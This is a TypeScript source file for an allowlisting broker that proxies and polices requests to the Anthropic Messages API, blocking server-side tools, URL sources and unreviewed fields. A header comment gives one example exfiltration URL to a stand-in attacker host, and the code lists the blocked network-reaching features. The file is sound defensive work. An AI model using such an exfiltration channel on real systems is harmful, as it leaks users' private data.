// Allowlisted pass-through to the Anthropic Messages API.
//
// OpenClaw's `anthropic` provider points its baseUrl at <broker>/anthropic and
// sends the broker client token as its "API key". The broker checks that
// token, enforces the request policy below, swaps in the real key and streams
// the upstream response back unchanged.
//
// Policy (deny by default):
//   - Only POST /v1/messages and /v1/messages/count_tokens.
//   - `model` must match an allowlisted glob.
//   - Only allowlisted top-level request fields. A new API feature that makes
//     Anthropic reach the network (like `mcp_servers` or `container`) arrives
//     as a new field, so it stays blocked until someone reviews and adds it.
//   - `anthropic-beta` values outside the allowlist are dropped (and logged).
//   - No Anthropic server-side tools (web_fetch, web_search, code_execution,
//     computer use, ...) and no `mcp_servers` / `container`: those would let a
//     request reach the internet from Anthropic's side, bypassing OpenClaw's
//     tool policy. Only plain client-defined tools are allowed.
//   - Content blocks (in `messages` and `system`) must be of an allowlisted
//     type, and image/document sources must be inline. A `{"type":"url"}`
//     source makes Anthropic fetch that URL, which is an exfiltration channel
//     (e.g. https://attacker.example/?q=<private data>).
//   - The body sent upstream is re-serialized from the parsed, checked body,
//     never the raw bytes, so a parser difference (e.g. duplicate keys) can't
//     smuggle anything past the checks.

import { once } from "node:events";
import type { IncomingMessage, ServerResponse } from "node:http";
import { log } from "./log.ts";

export const ALLOWED_PATHS = new Set(["/v1/messages", "/v1/messages/count_tokens"]);

// Request headers forwarded upstream. Everything else (including the client's
// own credentials) is dropped.
// `anthropic-beta` is handled separately (filtered against an allowlist).
const FORWARD_REQUEST_HEADERS = ["anthropic-version", "content-type", "accept"];

// Top-level request fields a client may send. Everything else (mcp_servers,
// container, future features) is rejected.
export const ALLOWED_TOP_LEVEL_FIELDS = new Set([
    "model",
    "messages",
    "system",
    "max_tokens",
    "metadata",
    "stop_sequences",
    "stream",
    "temperature",
    "top_p",
    "top_k",
    "tools",
    "tool_choice",
    "thinking",
    "service_tier",
    "output_config",
]);

// Keys allowed inside `output_config`. Both only shape the model's output:
// `effort` (sent with adaptive thinking) and `format` (structured output).
export const ALLOWED_OUTPUT_CONFIG_FIELDS = new Set(["effort", "format"]);

// Beta flags that only change model behaviour or limits, not what Anthropic
// fetches or runs. Not here on purpose: web-fetch, code-execution, mcp-client,
// files-api, computer-use, skills.
export const DEFAULT_ALLOWED_BETAS = [
    "prompt-caching-2024-07-31",
    "extended-cache-ttl-2025-04-11",
    "interleaved-thinking-2025-05-14",
    "fine-grained-tool-streaming-2025-05-14",
    "token-efficient-tools-2025-02-19",
    "output-128k-2025-02-19",
    "context-1m-2025-08-07",
];

// Splits an `anthropic-beta` header into allowed and dropped flags.
export function filterBetas(
    header: string | undefined,
    allowed: readonly string[],
): { kept: string[]; dropped: string[] } {
    const kept: string[] = [];
    const dropped: string[] = [];
    for (const flag of (header ?? "").split(",")) {
        const f = flag.trim();
        if (f === "") continue;
        (allowed.includes(f) ? kept : dropped).push(f);
    }
    return { kept, dropped };
}

export type PolicyResult = { ok: true; model: string } | { ok: false; status: number; message: string };

export function globToRegExp(glob: string): RegExp {
    const escaped = glob.replace(/[.+?^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*");
    return new RegExp(`^${escaped}$`);
}

export function modelAllowed(model: string, globs: readonly string[]): boolean {
    return globs.some((g) => globToRegExp(g).test(model));
}

function isRecord(v: unknown): v is Record<string, unknown> {
    return typeof v === "object" && v !== null && !Array.isArray(v);
}

// Content block types a client may send. Anything else (server_tool_use,
// mcp_tool_use, container_upload, future types, ...) is rejected.
const ALLOWED_BLOCK_TYPES = new Set([
    "text",
    "image",
    "document",
    "tool_use",
    "tool_result",
    "thinking",
    "redacted_thinking",
]);

// Inline sources only. `url` makes Anthropic fetch the URL; `file` refers to
// the Files API, which the broker doesn't expose.
const ALLOWED_SOURCE_TYPES = new Set(["base64", "text", "content"]);

// Nesting is shallow in practice (tool_result -> blocks, document -> blocks).
const MAX_BLOCK_DEPTH = 4;

type Denial = { ok: false; status: number; message: string };

function deny(status: number, message: string): Denial {
    return { ok: false, status, message };
}

// Checks a `content` value: a plain string, or an array of content blocks.
export function checkContent(content: unknown, where: string, depth = 0): Denial | null {
    if (typeof content === "string") return null;
    if (!Array.isArray(content)) return deny(400, `${where} must be a string or an array`);
    if (depth > MAX_BLOCK_DEPTH) return deny(400, `${where} is nested too deeply`);
    for (const block of content) {
        const denial = checkBlock(block, where, depth);
        if (denial !== null) return denial;
    }
    return null;
}

function checkBlock(block: unknown, where: string, depth: number): Denial | null {
    if (!isRecord(block)) return deny(400, `${where}: content block must be an object`);
    const type = block["type"];
    if (typeof type !== "string" || !ALLOWED_BLOCK_TYPES.has(type)) {
        return deny(403, `${where}: content block type not allowed by broker: ${JSON.stringify(type)}`);
    }
    if (type === "image" || type === "document") {
        const source = block["source"];
        if (!isRecord(source)) return deny(400, `${where}: ${type} block needs a source`);
        const sourceType = source["type"];
        if (typeof sourceType !== "string" || !ALLOWED_SOURCE_TYPES.has(sourceType)) {
            return deny(403, `${where}: ${type} source not allowed by broker: ${JSON.stringify(sourceType)}`);
        }
        if (sourceType === "content") return checkContent(source["content"], where, depth + 1);
    }
    if (type === "tool_result" && block["content"] !== undefined) {
        return checkContent(block["content"], where, depth + 1);
    }
    return null;
}

function checkMessages(body: Record<string, unknown>): Denial | null {
    const system = body["system"];
    if (system !== undefined) {
        const denial = checkContent(system, "system");
        if (denial !== null) return denial;
    }
    const messages = body["messages"];
    if (!Array.isArray(messages)) return deny(400, "messages must be an array");
    for (const [i, message] of messages.entries()) {
        if (!isRecord(message)) return deny(400, `messages[${i}] must be an object`);
        const denial = checkContent(message["content"], `messages[${i}]`);
        if (denial !== null) return denial;
    }
    return null;
}

export function checkRequest(path: string, body: unknown, allowedModels: readonly string[]): PolicyResult {
    if (!ALLOWED_PATHS.has(path)) {
        return { ok: false, status: 404, message: `endpoint not allowed by broker: ${path}` };
    }
    if (!isRecord(body)) {
        return { ok: false, status: 400, message: "request body must be a JSON object" };
    }
    const model = body["model"];
    if (typeof model !== "string" || model === "") {
        return { ok: false, status: 400, message: "missing model" };
    }
    if (!modelAllowed(model, allowedModels)) {
        return { ok: false, status: 403, message: `model not allowed by broker: ${model}` };
    }
    for (const field of Object.keys(body)) {
        if (!ALLOWED_TOP_LEVEL_FIELDS.has(field)) {
            return { ok: false, status: 403, message: `field not allowed by broker: ${field}` };
        }
    }
    const tools = body["tools"];
    if (tools !== undefined) {
        if (!Array.isArray(tools)) {
            return { ok: false, status: 400, message: "tools must be an array" };
        }
        for (const tool of tools) {
            if (!isRecord(tool)) {
                return { ok: false, status: 400, message: "tool must be an object" };
            }
            const type = tool["type"];
            if (type !== undefined && type !== "custom") {
                const name = typeof tool["name"] === "string" ? tool["name"] : "?";
                return {
                    ok: false,
                    status: 403,
                    message: `server-side tool not allowed by broker: ${JSON.stringify(type)} (${name})`,
                };
            }
        }
    }
    const outputConfig = body["output_config"];
    if (outputConfig !== undefined) {
        if (!isRecord(outputConfig)) return deny(400, "output_config must be an object");
        for (const key of Object.keys(outputConfig)) {
            if (!ALLOWED_OUTPUT_CONFIG_FIELDS.has(key)) {
                return deny(403, `output_config field not allowed by broker: ${key}`);
            }
        }
    }
    const denial = checkMessages(body);
    if (denial !== null) return denial;
    return { ok: true, model };
}

export function anthropicError(status: number, message: string): string {
    const type =
        status === 403
            ? "permission_error"
            : status === 404
              ? "not_found_error"
              : status === 401
                ? "authentication_error"
                : status === 413
                  ? "request_too_large"
                  : status === 429
                    ? "rate_limit_error"
                    : status >= 500
                      ? "api_error"
                      : "invalid_request_error";
    return JSON.stringify({ type: "error", error: { type, message } });
}

export function sendAnthropicError(res: ServerResponse, status: number, message: string): void {
    res.writeHead(status, { "content-type": "application/json" });
    res.end(anthropicError(status, message));
}

export interface Usage {
    input_tokens?: number;
    output_tokens?: number;
    cache_read_input_tokens?: number;
    cache_creation_input_tokens?: number;
}

const USAGE_KEYS = [
    "input_tokens",
    "output_tokens",
    "cache_read_input_tokens",
    "cache_creation_input_tokens",
] as const;

function mergeUsage(into: Usage, from: unknown): void {
    if (!isRecord(from)) return;
    for (const key of USAGE_KEYS) {
        const v = from[key];
        if (typeof v === "number") into[key] = v;
    }
}

// Extracts token usage from a streamed (SSE) Messages response without
// buffering it: message_start carries input usage, message_delta the final
// output usage. Fed chunk by chunk as bytes pass through.
export class SseUsageScanner {
    readonly usage: Usage = {};
    private buffer = "";
    private readonly decoder = new TextDecoder();

    push(chunk: Uint8Array): void {
        this.buffer += this.decoder.decode(chunk, { stream: true });
        let nl: number;
        while ((nl = this.buffer.indexOf("\n")) >= 0) {
            const line = this.buffer.slice(0, nl).trimEnd();
            this.buffer = this.buffer.slice(nl + 1);
            if (!line.startsWith("data:")) continue;
            this.handleData(line.slice(5).trim());
        }
        // Guard against an unbounded line (no newline for a long time).
        if (this.buffer.length > 1024 * 1024) this.buffer = "";
    }

    private handleData(data: string): void {
        let event: unknown;
        try {
            event = JSON.parse(data);
        } catch {
            return;
        }
        if (!isRecord(event)) return;
        if (event["type"] === "message_start" && isRecord(event["message"])) {
            mergeUsage(this.usage, event["message"]["usage"]);
        } else if (event["type"] === "message_delta") {
            mergeUsage(this.usage, event["usage"]);
        }
    }
}

export function usageFromJson(body: string): Usage {
    const usage: Usage = {};
    try {
        const parsed: unknown = JSON.parse(body);
        if (isRecord(parsed)) mergeUsage(usage, parsed["usage"]);
    } catch {
        // Not JSON (e.g. an upstream HTML error page) — nothing to log.
    }
    return usage;
}

export interface AnthropicProxyOptions {
    upstream: string;
    apiKey: string;
    allowedModels: readonly string[];
    allowedBetas: readonly string[];
    maxRequestBytes: number;
    fetchImpl?: typeof fetch;
}

export async function readBody(req: IncomingMessage, maxBytes: number): Promise<Buffer | null> {
    const chunks: Buffer[] = [];
    let size = 0;
    for await (const chunk of req as AsyncIterable<Buffer>) {
        size += chunk.length;
        if (size > maxBytes) return null;
        chunks.push(chunk);
    }
    return Buffer.concat(chunks);
}

// Handles one request whose path has already had the /anthropic prefix
// stripped and whose client token has already been verified.
export async function proxyAnthropic(
    req: IncomingMessage,
    res: ServerResponse,
    path: string,
    opts: AnthropicProxyOptions,
): Promise<void> {
    const started = Date.now();
    if (req.method !== "POST") {
        sendAnthropicError(res, 405, "only POST is allowed");
        return;
    }
    if (!ALLOWED_PATHS.has(path)) {
        sendAnthropicError(res, 404, `endpoint not allowed by broker: ${path}`);
        return;
    }

    const raw = await readBody(req, opts.maxRequestBytes);
    if (raw === null) {
        sendAnthropicError(res, 413, "request body too large");
        return;
    }
    let body: unknown;
    try {
        body = JSON.parse(raw.toString("utf8"));
    } catch {
        sendAnthropicError(res, 400, "request body is not valid JSON");
        return;
    }

    const verdict = checkRequest(path, body, opts.allowedModels);
    if (!verdict.ok) {
        log("anthropic.denied", { path, status: verdict.status, reason: verdict.message });
        sendAnthropicError(res, verdict.status, verdict.message);
        return;
    }

    const headers = new Headers();
    for (const name of FORWARD_REQUEST_HEADERS) {
        const value = req.headers[name];
        if (typeof value === "string") headers.set(name, value);
    }
    const rawBeta = req.headers["anthropic-beta"];
    const betas = filterBetas(Array.isArray(rawBeta) ? rawBeta.join(",") : rawBeta, opts.allowedBetas);
    if (betas.kept.length > 0) headers.set("anthropic-beta", betas.kept.join(","));
    if (betas.dropped.length > 0) {
        log("anthropic.beta_dropped", { path, model: verdict.model, betas: betas.dropped.join(",") });
    }
    if (!headers.has("anthropic-version")) headers.set("anthropic-version", "2023-06-01");
    headers.set("content-type", "application/json");
    headers.set("x-api-key", opts.apiKey);

    // Abort the upstream request if the client goes away mid-stream.
    const abort = new AbortController();
    res.on("close", () => {
        if (!res.writableFinished) abort.abort();
    });

    const fetchImpl = opts.fetchImpl ?? fetch;
    let upstream: Response;
    try {
        upstream = await fetchImpl(new URL(path, opts.upstream), {
            method: "POST",
            headers,
            // The checked object, not `raw`: see the policy note at the top.
            body: JSON.stringify(body),
            signal: abort.signal,
        });
    } catch (err) {
        log("anthropic.upstream_error", { path, model: verdict.model, error: String(err) });
        if (!res.headersSent) sendAnthropicError(res, 502, "upstream request failed");
        return;
    }

    const outHeaders: Record<string, string> = {};
    upstream.headers.forEach((value, name) => {
        if (
            name === "content-type" ||
            name === "request-id" ||
            name === "retry-after" ||
            name.startsWith("anthropic-")
        ) {
            outHeaders[name] = value;
        }
    });
    res.writeHead(upstream.status, outHeaders);

    const streaming = (upstream.headers.get("content-type") ?? "").includes("text/event-stream");
    const scanner = new SseUsageScanner();
    const collected: Uint8Array[] = [];
    let collectedBytes = 0;
    try {
        if (upstream.body !== null) {
            for await (const chunk of upstream.body as AsyncIterable<Uint8Array>) {
                // Respect backpressure so a slow client can't make the broker
                // buffer the whole response. The abort signal (client gone)
                // rejects the wait instead of hanging on a `drain` that never
                // comes.
                if (!res.write(chunk)) await once(res, "drain", { signal: abort.signal });
                if (streaming) {
                    scanner.push(chunk);
                } else if (collectedBytes < 1024 * 1024) {
                    collected.push(chunk);
                    collectedBytes += chunk.length;
                }
            }
        }
        res.end();
    } catch (err) {
        log("anthropic.stream_error", { path, model: verdict.model, error: String(err) });
        res.destroy();
        return;
    }

    const usage = streaming ? scanner.usage : usageFromJson(Buffer.concat(collected).toString("utf8"));
    log("anthropic.request", {
        path,
        model: verdict.model,
        status: upstream.status,
        streaming,
        ms: Date.now() - started,
        ...usage,
    });
}
